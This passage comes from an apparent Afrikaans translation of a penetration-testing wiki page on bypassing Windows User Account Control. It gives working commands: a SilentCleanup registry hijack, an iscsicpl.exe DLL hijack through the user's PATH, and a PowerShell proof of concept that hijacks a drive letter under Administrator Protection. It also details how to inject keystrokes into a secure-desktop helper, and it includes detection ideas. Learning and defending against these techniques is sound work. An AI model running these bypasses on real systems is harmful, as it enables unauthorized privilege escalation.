reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

As die taak die pad op daardie bouweergawe tussen aanhalingstekens plaas, probeer weer met ’n loonvrag wat op ’n aanhalingsteken eindig (byvoorbeeld `cmd.exe"`). Maak altyd `HKCU\Environment\windir` ná die toetsing skoon.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Meer UAC-omseiling

Baie klassieke UAC-omseilings wat UI-vloeie, COM-objekte of interaksie met die werkskerm misbruik, vereis ’n **volledig interaktiewe sessie** met die slagoffer; ’n algemene `nc.exe`-dop of ’n diens wat in **Sessie 0** loop, is dikwels nie genoeg nie.

Jy kan dit dikwels met ’n **meterpreter** -sessie oplos. Migreer na ’n **proses** waarvan die **Sessie** -waarde gelyk is aan **1**:

![Stel ms-settings op ’n pasgemaakte uitbreiding (.thm) en koppel daardie uitbreiding aan ons loonvrag - Meer UAC-omseiling: Jy kan dit met ’n meterpreter-sessie verkry. Migreer na ’n proses met die Sessie...](<../../images/image (863).png>)

(_explorer.exe_ behoort te werk)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>UAC-omseiling met GUI

As jy toegang tot ’n **GUI het, kan jy eenvoudig die UAC-aanporboodskap aanvaar** wanneer dit verskyn; jy het nie werklik ’n tegniese omseiling nodig nie. Daarom is die verkryging van ’n GUI-sessie dikwels genoeg om die praktiese hindernis wat UAC byvoeg, te omseil.

Verder, as jy ’n GUI-sessie kry wat iemand gebruik het (moontlik via RDP), sal daar **sommige nutsprogramme wees wat as administrateur loop** van waar jy byvoorbeeld ’n **cmd** **direk as administrateur** kan **laat loop** sonder dat UAC jou weer daarvoor vra, soos met [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Dit kan ’n bietjie meer **sluipend** wees.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Raserige brute-force-UAC-omseiling

As geraas aanvaarbaar is, kan ’n nutsprogram soos [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) herhaaldelik verhoogde regte aanvra totdat die gebruiker dit aanvaar.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Jou eie omseiling - Basiese metodologie vir UAC-omseiling

As jy na **UACME** kyk, sal jy sien dat **baie UAC-omseilings DLL-kaping misbruik** (dikwels deur ’n verhoogde binêre lêer ’n aanvallerbeheerde DLL vanaf ’n skryfbare pad te laat laai). [Lees dit om te leer hoe om ’n DLL-kapingskwesbaarheid te vind](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Vind ’n binêre lêer wat **outomaties verhoog word** (kontroleer dat dit op ’n hoë integriteitsvlak loop wanneer dit uitgevoer word).
2. Gebruik procmon om gebeurtenisse met "**NAAM NIE GEVIND NIE**" te vind wat kwesbaar kan wees vir **DLL-kaping**.
3. Jy sal waarskynlik die DLL in sekere **beskermde paaie** moet **skryf** (soos C:\Windows\System32) waar jy nie skryftoestemmings het nie. Jy kan dit soos volg omseil:
   1. **wusa.exe**: Windows 7, 8 en 8.1. Dit laat jou toe om die inhoud van ’n CAB-lêer in beskermde paaie uit te pak (omdat hierdie nutsprogram vanaf ’n hoë integriteitsvlak uitgevoer word).
   2. **IFileOperation**: Windows 10.
4. Berei ’n **skrip** voor om jou DLL na die beskermde pad te kopieer en die kwesbare, outomaties verhoogde binêre lêer uit te voer.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Nog ’n UAC-omseilingstegniek

Dit behels dat daar dopgehou word of ’n **outomaties verhoogde binêre lêer** probeer om vanuit die **register** die **naam/pad** van ’n **binêre lêer** of **opdrag** wat **uitgevoer** moet word, te **lees** (dit is interessanter as die **HKCU** soek).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>UAC-omseiling via `SysWOW64\iscsicpl.exe` + DLL-kaping deur die gebruiker se `PATH`

Die 32-bis `C:\Windows\SysWOW64\iscsicpl.exe` is ’n **outomaties verhoogde** binêre lêer wat misbruik kan word om `iscsiexe.dll` volgens die soekvolgorde te laai. As jy ’n kwaadwillige `iscsiexe.dll` in ’n **skryfbare gebruikerslêergids** kan plaas en dan die huidige gebruiker se `PATH` wysig (byvoorbeeld via `HKCU\Environment\Path`) sodat daardie lêergids deursoek word, kan Windows die aanvaller se DLL binne die verhoogde `iscsicpl.exe`-proses laai **sonder om ’n UAC-aanporboodskap te wys**.<sup>[[1]](#references)[[6]](#references)</sup>

Praktiese notas:
- Dit is nuttig wanneer die huidige gebruiker in **Administrators** is, maar weens UAC op **Medium Integrity** werk.
- Die **SysWOW64** -kopie is die relevante een vir hierdie omseiling. Behandel die **System32** -kopie as ’n afsonderlike binêre lêer en valideer die gedrag onafhanklik.
- Die primitief is ’n kombinasie van **outomatiese verhoging** en **DLL-soekvolgorde-kaping**, daarom is dieselfde ProcMon-werkvloei wat vir ander UAC-omseilings gebruik word nuttig om die ontbrekende DLL-laai te valideer.

Minimale vloei:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Opsporingsidees:
- Stel ’n waarskuwing in vir `reg add` / registerinskrywings na `HKCU\Environment\Path` wat onmiddellik gevolg word deur die uitvoering van `C:\Windows\SysWOW64\iscsicpl.exe`.
- Soek na `iscsiexe.dll` in **gebruikerbeheerde** liggings soos `%TEMP%` of `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Korreleer `iscsicpl.exe`-bekendstellings met onverwagte kindprosesse of DLL-laaie van buite die gewone Windows-gidse.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Nuwer navorsing wat afsonderlik nagegaan moet word

Sommige aanvalskettings ná 2024 lyk nie meer soos die klassieke registerkapings met `HKCU\Software\Classes` nie. Byvoorbeeld, vergiftiging van die aktiveringskontekskas kan ’n **skyfherkoppeling** en **DLL-herleiding** kombineer om van medium na hoë integriteit oor te skakel deur vertroude UI-/outomaties verhoogde binêre lêers soos `ctfmon.exe` en latere teikens soos `fodhelper.exe`. In plaas daarvan om die groot PoC hier te dupliseer, kyk na die bondige loonvragvoorbeelde by:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection (voorskou): kaping van ’n skyfletter via ’n DOS-toestelkaart per aanmeldingsessie

> [!NOTE]
> Vanaf Augustus 2026 beskryf Microsoft Administrator Protection steeds as ’n **Insider-voorskou**: die ontplooiing van Oktober 2025 is teruggetrek en word vir ’n latere datum beplan. Bevestig dat **Admin Approval Mode with Administrator protection** werklik geaktiveer is en dat die toestel herbegin is voordat hierdie aanvalskettings getoets word; ’n onveranderde 25H2-weergawestring alleen bewys nie dat die funksie aktief is nie.<sup>[[10]](#references)</sup>

Vir die volledige aanvalsoppervlak van `RAiLaunchAdminProcess` / UIAccess op Windows 11 25H2-voorskoubouweergawes, besoek die toegewyde bladsy:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2 “Administrator Protection” gebruik skadu-admintokens met kaarte per sessie `\Sessions\0\DosDevices/<LUID>`. Die gids word luiweg deur `SeGetTokenDeviceMap` geskep wanneer `\??` die eerste keer opgelos word. As die aanvaller die skadu-admintoken slegs op **SecurityIdentification**-vlak naboots, word die gids geskep met die aanvaller as **eienaar** (erf `CREATOR OWNER`), wat skyfletterskakels moontlik maak wat voorkeur bo `\GLOBAL??` geniet.<sup>[[7]](#references)</sup>

**Stappe:**

1. Roep vanuit ’n sessie met lae voorregte `RAiProcessRunOnce` aan om ’n skadubeheerder se `runonce.exe` sonder ’n prompt te laat begin.
2. Dupliseer sy primêre token as ’n **identifikasie** -token en boots dit na terwyl jy `\??` oopmaak om die skepping van `\Sessions\0\DosDevices/<LUID>` onder aanvallerseienaarskap af te dwing.
3. Skep daar ’n `C:`-simboliese skakel wat na aanvallerbeheerde berging wys; daaropvolgende lêerstelseltoegang in daardie sessie los `C:` na die aanvaller se pad op, wat DLL-/lêerkaping sonder ’n prompt moontlik maak.

**PowerShell-PoC (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Op voorskougasheerrekenaars teken Administrator Protection goedkeurings en mislukkings as ETW-gebeurtenisse **15031** en **15032** aan onder die `Microsoft-Windows-LUA`-verskaffer. Die gebeure sluit die versoeker se SID, toepassingspad, uitkoms, bestuurde administrateurrekening en verifikasiemetode in, dus laat herhaalde uitbuitingspogings of mislukte UI-beheer nie geen telemetriedata na nie.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Invoer vanaf die veilige werkskerm word deur ’n skryfbare ringbuffer in gedeelde geheue aangestuur

’n Hulpdiens vir die veilige werkskerm kan die UAC-aanporboodskap ondermyn as ’n gebruiker met medium integriteit na die invoer-IPC daarvan kan skryf. In die gerapporteerde Steam-ontwerp begin `IClientSecureDesktop::BStartStreaming` `secure_desktop_capture.exe` as SYSTEM op `winsta0\winlogon`. Dit stel `Global\SecureDesktopInput_mem-IPCWrapper` beskikbaar met gebruikerstoegang `GENERIC_ALL`; die hulpdiens verwerk ringinskrywings en roep `SendInput` op die veilige werkskerm aan. Dit verskil van UIAccess of die verandering van `PromptOnSecureDesktop`: invoer word aangestuur deur ’n proses wat reeds daar loop. Sien die [diens-IPC-inisialisering](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) vir hoe die kliënt hierdie hanteerder bereik. <sup>[[15]](#references)[[16]](#references)</sup>

Die ring het 128 gleuwe van 173 grepe. Sy skryf- en leestellers is by `0x414` en `0x418`, met gleuf `N` by `0x41c + 173*N`. Stel die gleuf se eerste greep op `0` vir gewone teks, kopieer ’n 40-greep Windows-`INPUT` onmiddellik daarna, en verhoog dan die skryfteller. Vir ’n administrateur met medium integriteit wat ’n toestemmingsaanporboodskap sien, kan ’n sleutel-af-en-sleutel-op vir die `Y`-sleutel die bevestigende UAC-beheer aktiveer nadat ’n uitvoerbare lêer wat verhoogde regte versoek, begin is; dit kan nie ’n standaardgebruiker se aanporboodskap vir aanmeldbewyse beantwoord nie. Die **toestemmingshek maak steeds saak**: die hulpdiens stuur invoer slegs aan nadat die gebruiker die `InputEnabled`-aanporboodskap vir die huidige magtigingstydperk van 90 dae goedgekeur het. ’n Lees-/skryfbare kartering alleen bewys nie dat invoer die aanporboodskap bereik nie; vergelyk die leesteller voor en ná ’n beheerde toets. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Hoe Gebruikersrekeningbeheer werk](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Versameling UAC-omseilingstegnieke](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Versoenbaarheidsskandeerder en lanseerder vir UAC-omseiling](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI gebruik KI om PowerShell-agterdeure te genereer](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operasie TrueChaos: Uitbuiting van ’n nuldagkwesbaarheid teen Suidoos-Asiatiese regeringsdoelwitte](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Omseiling van Windows Administrator Protection](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Omseiling van UAC met die SilentCleanup-taak](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Omseilings van UnifiedConsent, TabTip en Narrator se Altyd in kennis stel](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Administrateurbeskerming](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Roep plaaslike Windows-RPC-bedieners vanuit .NET aan](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte verbeter CoolClient met ’n ondertekende Windows-kernelnutsding](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: ’n Volledig onopspoorbare Windows-trojaan wat gebou is om te spioeneer, te steel en te terroriseer](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Draai die klep](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Bewys-van-konsep-kodevoorbeelde vir Draai die klep](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Oorspronklike PoC vir QuickAssist UAC-omseiling](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2-beleid vir BrowserExecutableFolder](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – om Administrateurbeskerming te omseil deur UI-toegang te misbruik](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
